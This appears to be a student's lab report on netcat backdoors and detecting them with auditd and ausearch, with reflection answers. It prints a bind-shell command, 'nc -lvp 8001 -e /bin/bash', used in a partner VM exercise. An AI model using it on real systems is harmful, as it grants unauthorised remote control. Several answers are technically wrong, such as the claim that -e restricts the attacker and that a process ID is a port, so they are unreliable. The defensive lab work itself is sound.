In this lab, I learned how adversaries set backdoor's to maintain access and infiltrate systems. The first of the lab is updating the VM and moving on to installing Auditd, which allows you to collect and write log audit log file records to the disk and can be viewed by ausearch. Command: sudo apt install auditd audispd-plugins. In  order to run auditd you have to go through the following commands: sudo systemctl enable auditd, sudo systemctl start auditd, sudo systemctl status.

Checking ausearch command: sudo ausearch -m USER_LOGIN -ts recent.

After that I inputted the audit rules in a separated file. 

Part three of the lab is my partner infiltrating my VM through the use of my IP address, enabling both of us to have a proper communication passing around information. Where one is listening and the other writing out information
Command: nc -lvp 8001 -listening
Command: nc x.x.x.x 8001- writing to x.x.x.x
Command: nc -lvp 8001 -e /bin/bash -enables me to see what my partner wrote in my computer. This also means he has control of my computer

In the last part of the lab, we use ausearch to see the rules we created in our file
Command: sudo ausearch -k bash-from-nc -i | grep 8001 -filters events and puts port information into readable values
Command: sudo ausearch -k socket-bind | grep 8001 - to see the results of the bind rule
Command: sudo ausearch -k socket-connect -i | grep 8001 -to see the results of the connect rule

Reflection: 

Explain, in your own words, how the nc -lvp 8001 listener and nc X.X.X.X 8001 client produced an interactive shell. Which side is executing the shell process in each variant?

The nc -lvp 8001 allows to listen to whatever is happening on port 8001 and nc x.x.x.x 8001 is executing the shell process in each variant, they have full control.

What is the difference in behavior between nc -lvp 8001 and nc -lvp 8001 -e /bin/bash? Why does the -e option change the attacker's capabilities?
Why does sending plain text (e.g., echo “password is 1337” > FakeEvidenceHere.txt) demonstrate persistence of command execution, and where is that file stored?

nc -lvp 8001 means you're listening to activities and nc -lvp 8001 -e /bin/bash makes sure there's connection, while the system runs /bin/bash shell redirecting its input and output over the network connection. The -e option change the attacker's capabilities because it restrict the power of their control over your computer. Sending plain shows persistence of command execution because it shows the attacker trying to find a footing in your system. This file is stored in your terminal.

How might an attacker escalate from his simple shell to long-term control? List at least three techniques (e.g., persistence mechanisms, privilege escalation, scheduling tasks).

An attacker might escalate his simple shell to long-term control by being persistence in stealing your system data. Privilege escalation, Persistence mechanisms, manipulation.

Examine the ausearch output from your bash-from-nc rule. What specific information does the audit log capture about the bash execution? Identify at least 4 key fields (e.g., timestamp, user, process ID, parent process) and explain why each would be valuable to a security analyst.

It captured, the auid, uid, gid, euid, suid ect... 
Timestamp: 02/16/2026 14:12:44.506:276 - it shows when it was executed
user: Larry - which system was affected
process id: 8001 -the port number
msg=audit(.........)

Your audit rule captured the bash execution on port 8001. If an attacker used port 443 instead (HTTPS), would your current rules still detect the activity? Why or why not? How might you modify your audit rules to be more flexible?

It probably will be detect the activity by changing port number when writing out the command execution. I'll modify whereas it's able to detect automatically. 

    

